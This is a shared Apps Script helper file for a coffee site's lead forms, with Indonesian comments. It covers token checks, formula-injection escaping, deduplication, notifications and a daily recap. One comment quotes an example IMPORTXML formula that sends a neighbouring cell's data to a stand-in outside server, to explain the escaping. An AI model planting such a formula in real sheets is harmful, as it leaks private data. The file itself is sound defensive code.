/**
 * Sumber kanonik untuk blok yang sama di keempat berkas .gs di folder ini.
 *
 * Berkas ini TIDAK ditempel ke Apps Script mana pun. Tiap Sheet adalah project
 * Apps Script yang berdiri sendiri dan tidak bisa saling memuat modul, jadi
 * keempat berkas lain memang harus membawa salinannya masing-masing. Yang
 * berbahaya bukan salinannya, melainkan salinan yang menyimpang: yang
 * diduplikasi di sini kebetulan justru perbandingan token dan pencegahan
 * formula injection, dan berkas .gs tidak ikut ter-build maupun ter-deploy —
 * tidak ada apa pun yang memberi tahu kalau satu berkas tertinggal di versi
 * lama.
 *
 * Karena itu ada scripts/apps-script/shared.test.ts, yang membandingkan isi
 * semua fungsi di bawah dengan salinannya di tiap berkas dan menggagalkan CI
 * kalau ada yang berbeda. Yang dibandingkan hanya kodenya; komentar sengaja
 * boleh berbeda per berkas, karena sebagian butuh catatan yang khas formnya
 * (lihat tambahan soal kolom Portfolio di vendor-form.gs).
 *
 * Cara mengubah salah satu fungsi ini:
 * 1. Ubah di sini lebih dulu.
 * 2. Jalankan `pnpm test` — tesnya akan menyebutkan berkas mana yang belum
 *    ikut diubah.
 * 3. Samakan keempatnya, lalu tempel ulang tiap berkas ke editor Apps Script
 *    masing-masing dan Deploy > Manage deployments > Version: New version.
 *    Selama langkah ini belum dilakukan, perubahannya tidak berlaku apa-apa.
 */

/**
 * Alamat tujuan notifikasi.
 *
 * Tidak ditulis sebagai konstanta: berkas .gs ikut ter-commit ke repo, jadi
 * alamat yang ditempel di dalamnya terbaca siapa pun yang bisa membuka
 * repo-nya. Urutannya: Script Property "NOTIFY_EMAIL" kalau diisi, kalau tidak
 * alamat akun yang menjalankan script — deployment-nya memakai "Execute as:
 * Me", jadi itu pemilik Sheet-nya sendiri.
 */
function notifyEmail() {
  const configured =
    PropertiesService.getScriptProperties().getProperty("NOTIFY_EMAIL") || "";
  return configured || Session.getEffectiveUser().getEmail();
}

/**
 * Perbandingan token yang lamanya tidak bergantung pada isi secret.
 *
 * `!==` biasa berhenti di karakter pertama yang berbeda, sehingga waktu
 * responsnya membocorkan secret sedikit demi sedikit. Versi sebelumnya sudah
 * menutup itu, tapi masih membandingkan panjangnya lebih dulu lalu keluar
 * seketika kalau berbeda: panjang secret ikut terbaca dari waktu respons, dan
 * itu memangkas ruang tebakan sebelum menebaknya dimulai. Sekarang panjangnya
 * ikut dilipat ke dalam `diff`, dan perulangannya mengikuti panjang kiriman
 * (yang memang sudah diketahui pengirimnya), bukan panjang secret.
 *
 * Secret kosong ditolak lebih dulu karena sisa fungsi ini memakainya sebagai
 * pembagi. Pemanggilnya memang sudah berhenti sebelum sampai ke sini kalau
 * secret-nya kosong, tapi fungsi ini tidak boleh bergantung pada urutan itu.
 */
function tokenMatches(candidate, secret) {
  if (typeof candidate !== "string" || secret.length === 0) return false;
  let diff = candidate.length ^ secret.length;
  for (let i = 0; i < candidate.length; i++) {
    diff |= candidate.charCodeAt(i) ^ secret.charCodeAt(i % secret.length);
  }
  return diff === 0;
}

/**
 * Karakter yang membuat Google Sheets memperlakukan isi sel sebagai formula,
 * bukan teks. Ditulis sebagai daftar karakter, bukan pola regex: bentuk regex
 * gampang salah tulis di sini — "=+-@" di dalam kurung siku terbaca sebagai
 * rentang dari "+" sampai "@", yang ikut menjaring semua angka.
 */
var RISKY_FIRST_CHARS = ["=", "+", "-", "@", "\t", "\r"];

/**
 * Isian form tidak pernah dibatasi karakternya di sisi server (yang diperiksa
 * hanya panjangnya), jadi tanpa ini isian seperti
 *   =IMPORTXML("https://server-asing/?bocor="&A2, "//a")
 * tersimpan sebagai formula hidup dan ikut berjalan begitu Sheet-nya dibuka,
 * membawa serta isi sel di sebelahnya ke luar. Apostrof di depan membuat Sheets
 * menyimpannya sebagai teks apa adanya, dan apostrofnya sendiri tidak terlihat
 * di sel.
 */
function safeCell(value) {
  var text = value === null || value === undefined ? "" : String(value);
  return RISKY_FIRST_CHARS.indexOf(text.charAt(0)) >= 0 ? "'" + text : text;
}

/**
 * Shared secret TIDAK ditulis di berkas .gs mana pun: berkas itu ikut
 * ter-commit ke repo, jadi nilai yang ditempel di dalamnya terbaca oleh siapa
 * pun yang punya akses repo beserta seluruh riwayatnya, padahal justru secret
 * inilah yang menahan orang asing memakai URL /exec. Simpan nilainya di Script
 * Properties: Apps Script > Project Settings > Script properties > Add script
 * property, nama "SHARED_SECRET", isinya sama persis dengan
 * FORMS_SHARED_SECRET di env Setup Node.js App cPanel (dan .env.local
 * lokal).
 *
 * Properti yang belum diisi menolak semua permintaan, bukan meloloskannya.
 * Sebelumnya kebalikannya: pemeriksaannya mematikan diri sendiri supaya secret
 * bisa dipasang tanpa menjatuhkan form yang sedang berjalan. Masa transisi itu
 * sudah lewat, dan sikap lamanya berbahaya justru karena tenang: deployment
 * ini memakai "Who has access: Anyone", jadi selama properti itu kosong URL
 * /exec menerima tulisan siapa saja ke Sheet dan memicu MailApp.sendEmail
 * sampai kuota hariannya habis, tanpa satu pun tanda bahwa penjaganya tidak
 * bekerja.
 *
 * Kalau properti ini hilang, yang terjadi sekarang kebalikannya dan memang
 * disengaja: tiap submit dijawab "unauthorized", route handler mencatatnya di
 * log, dan pengunjung melihat pesan gagal. Berisik, tapi ketahuan hari itu
 * juga.
 */
function isUnauthorized(e) {
  const secret =
    PropertiesService.getScriptProperties().getProperty("SHARED_SECRET") || "";
  if (!secret) return true;
  return !e || !e.parameter || !tokenMatches(e.parameter.token, secret);
}

/**
 * Berapa detik penanda kiriman diingat. Enam jam adalah batas terlama
 * CacheService, dan jauh di atas jeda antara jawaban "gagal" dan kiriman ulang
 * pengunjung.
 */
var SUBMISSION_TTL_SECONDS = 21600;

/**
 * Menjalankan `save` paling banyak sekali untuk satu submissionId.
 *
 * Route handler berhenti menunggu setelah batas waktunya, tapi eksekusi di sini
 * tidak ikut berhenti: barisnya tetap masuk Sheet, pengunjung dijawab gagal,
 * lalu mengirim ulang dengan penanda yang sama (lihat
 * lib/forms/submission-id.ts). Tanpa pemeriksaan ini kiriman kedua ditulis
 * sebagai baris baru dan emailnya terkirim dua kali.
 *
 * Kunci skrip dipegang selama memeriksa, menulis, dan mencatat penanda. Tanpa
 * kunci, kiriman ulang yang tiba saat eksekusi pertama belum selesai tidak
 * menemukan penandanya dan ikut menulis. Kunci yang sama juga menutup balapan
 * saat dua kiriman pertama ke Sheet kosong sama-sama menulis baris judul.
 * Email sengaja dikirim di luar kunci supaya kiriman lain tidak ikut menunggu
 * MailApp.
 *
 * Penanda yang tidak ada atau bentuknya tidak dikenal tidak menghalangi apa pun:
 * versi route handler yang belum mengirimnya tetap bisa menyimpan seperti biasa.
 *
 * Mengembalikan "saved", "duplicate", atau "busy" (kunci tidak didapat, jadi
 * route handler membalas gagal dan pengunjung bisa mencoba lagi).
 */
function saveOnce(params, save) {
  const candidate = typeof params.submissionId === "string" ? params.submissionId : "";
  const id = /^[0-9a-f-]{36}$/.test(candidate) ? candidate : "";
  const lock = LockService.getScriptLock();
  if (!lock.tryLock(15000)) return "busy";
  try {
    const cache = CacheService.getScriptCache();
    if (id && cache.get("submission:" + id)) return "duplicate";
    save();
    if (id) cache.put("submission:" + id, "1", SUBMISSION_TTL_SECONDS);
    return "saved";
  } finally {
    lock.releaseLock();
  }
}

/**
 * Mengirim email notifikasi dan melaporkan hasilnya, alih-alih menelannya.
 *
 * Kegagalannya tetap tidak membatalkan submit, karena datanya sudah aman di
 * Sheet. Yang berubah: hasilnya ikut dikembalikan ke route handler sebagai
 * `mail`, yang mencatatnya di log aplikasi. Sebelumnya kegagalan itu cuma masuk
 * Logger.log, dan begitu kuota MailApp habis lead terus masuk Sheet tanpa ada
 * yang tahu.
 */
function sendNotification(subject, body) {
  try {
    MailApp.sendEmail({ to: notifyEmail(), subject: subject, body: body });
    return "sent";
  } catch (err) {
    Logger.log("Gagal kirim email: " + err);
    return "failed";
  }
}

/**
 * Kolom asal kunjungan (UTM, gclid, fbclid), sama dengan ATTRIBUTION_FIELDS di
 * lib/forms/attribution.ts. Route handler hanya meneruskan nama-nama itu.
 */
function attributionFields() {
  return [
    { key: "utm_source", label: "UTM Source" },
    { key: "utm_medium", label: "UTM Medium" },
    { key: "utm_campaign", label: "UTM Campaign" },
    { key: "utm_content", label: "UTM Content" },
    { key: "utm_term", label: "UTM Term" },
    { key: "gclid", label: "GCLID" },
    { key: "fbclid", label: "FBCLID" },
  ];
}

/**
 * Nomor kolom untuk satu judul atribusi, dicari dari baris judul. Kalau belum
 * ada, judulnya ditambahkan di ujung kanan.
 *
 * Kolom dicari berdasarkan judulnya, bukan posisi tetap sesudah kolom form.
 * Sheet yang sudah berjalan punya baris judul lama yang tidak ditulis ulang
 * (appendRow judul hanya jalan di Sheet kosong), dan tim bisa saja sudah
 * menambah kolom sendiri di kanan, misalnya "Status Follow Up". Posisi tetap akan
 * menimpa kolom tim itu; pencarian judul menaruh kolom baru sesudahnya.
 */
function attributionColumn(sheet, label) {
  const width = sheet.getLastColumn();
  const header = width > 0 ? sheet.getRange(1, 1, 1, width).getValues()[0] : [];
  const index = header.indexOf(label);
  if (index >= 0) return index + 1;
  sheet.getRange(1, width + 1).setValue(label);
  return width + 1;
}

/**
 * Menulis asal kunjungan ke baris yang baru saja ditambahkan. Wajib dipanggil di
 * dalam saveOnce, tepat sesudah appendRow: kunci skrip yang dipegang saveOnce
 * yang menjamin getLastRow() masih menunjuk baris kiriman ini, bukan baris
 * kiriman lain yang masuk berbarengan.
 *
 * Kolom hanya dibuat untuk nilai yang ada, jadi Sheet yang tidak pernah
 * menerima lead dari iklan tidak bertambah kolom kosong.
 */
function writeAttribution(sheet, params) {
  const row = sheet.getLastRow();
  attributionFields().forEach(function (field) {
    const value = params[field.key];
    if (!value) return;
    sheet.getRange(row, attributionColumn(sheet, field.label)).setValue(safeCell(value));
  });
}

/**
 * Mengirim satu pesan ke grup tim lewat webhook yang sama dengan alert aplikasi
 * (lib/ops-alert.ts). Alamatnya di Script Property "OPS_ALERT_WEBHOOK_URL",
 * isinya sama persis dengan OPS_ALERT_WEBHOOK_URL di env cPanel. Seperti
 * SHARED_SECRET, jangan ditulis di berkas ini: URL itu memuat token bot.
 *
 * Mengembalikan "sent", "failed", atau "not-configured", dan tidak pernah
 * melempar, supaya pemanggilnya tidak perlu try/catch sendiri.
 */
function postToWebhook(text) {
  const url = PropertiesService.getScriptProperties().getProperty("OPS_ALERT_WEBHOOK_URL") || "";
  if (!url) return "not-configured";
  const body = "[kalihcoffee.com] " + text;
  try {
    const response = UrlFetchApp.fetch(url, {
      method: "post",
      contentType: "application/json",
      payload: JSON.stringify({ text: body, content: body }),
      muteHttpExceptions: true,
    });
    return response.getResponseCode() < 300 ? "sent" : "failed";
  } catch (err) {
    Logger.log("Gagal kirim ke webhook: " + err);
    return "failed";
  }
}

/**
 * Tanggal kemarin dengan jam Jakarta, berbentuk "yyyy-MM-dd". Zona waktunya
 * ditulis eksplisit, bukan mengikuti setelan project, karena setelan bawaan
 * project Apps Script belum tentu Asia/Jakarta, dan selisih tujuh jam cukup
 * untuk menggeser lead malam hari ke rekap tanggal yang salah.
 */
function yesterdayInJakarta(now) {
  return Utilities.formatDate(
    new Date(now.getTime() - 24 * 60 * 60 * 1000),
    "Asia/Jakarta",
    "yyyy-MM-dd"
  );
}

/**
 * Jumlah baris yang kolom Timestamp-nya jatuh di `day`.
 *
 * Seluruh kolom ditelusuri, tidak berhenti di tanggal yang lebih lama. Berhenti
 * lebih awal memang lebih hemat, tapi bergantung pada urutan baris, dan tim bisa
 * saja mengurutkan Sheet berdasarkan kolom lain. Isi Sheet ini ratusan sampai
 * ribuan baris, jadi ongkosnya tidak berarti.
 */
function countRowsOn(sheet, day) {
  if (!sheet || sheet.getLastRow() < 2) return 0;
  const stamps = sheet.getRange(2, 1, sheet.getLastRow() - 1, 1).getValues();
  let count = 0;
  for (let i = 0; i < stamps.length; i++) {
    const value = stamps[i][0];
    if (value instanceof Date && Utilities.formatDate(value, "Asia/Jakarta", "yyyy-MM-dd") === day) {
      count++;
    }
  }
  return count;
}

/**
 * Menyusun dan mengirim rekap kemarin untuk tab-tab di Sheet ini.
 *
 * Rekap tetap dikirim walaupun semuanya nol. Tanpa itu "tidak ada pesan" bisa
 * berarti dua hal yang sangat berbeda: memang tidak ada lead, atau trigger-nya
 * mati. Isinya cuma jumlah, tanpa isian pengunjung, dengan alasan yang sama
 * seperti notifikasi lead di lib/ops-alert.ts.
 */
function sendDailyRecap(title, sheets) {
  const spreadsheet = SpreadsheetApp.getActiveSpreadsheet();
  const day = yesterdayInJakarta(new Date());
  let total = 0;
  const lines = sheets.map(function (item) {
    const count = countRowsOn(spreadsheet.getSheetByName(item.sheetName), day);
    total += count;
    return "- " + item.label + ": " + count;
  });
  return postToWebhook(
    "Rekap lead " + day + ", " + title + ": " + total + " total\n" +
      lines.join("\n") + "\n" +
      spreadsheet.getUrl()
  );
}

/**
 * Jalankan SEKALI dari editor (pilih di dropdown lalu Run) untuk memasang
 * rekap harian jam 08.00 WIB. Kali pertama akan diminta Authorize ulang, karena
 * script ini sekarang juga memanggil URL luar dan mengatur trigger.
 *
 * Trigger lama dengan fungsi yang sama dihapus dulu, jadi aman dijalankan ulang:
 * tanpa itu tiap kali dijalankan menambah satu trigger lagi, dan rekapnya
 * terkirim dua, tiga kali sehari.
 *
 * Syaratnya Script Property OPS_ALERT_WEBHOOK_URL sudah diisi. Untuk mencoba
 * tanpa menunggu besok pagi, jalankan kirimRekapHarian langsung.
 */
function pasangRekapHarian() {
  ScriptApp.getProjectTriggers().forEach(function (trigger) {
    if (trigger.getHandlerFunction() === "kirimRekapHarian") ScriptApp.deleteTrigger(trigger);
  });
  ScriptApp.newTrigger("kirimRekapHarian")
    .timeBased()
    .atHour(8)
    .everyDays(1)
    .inTimezone("Asia/Jakarta")
    .create();
}
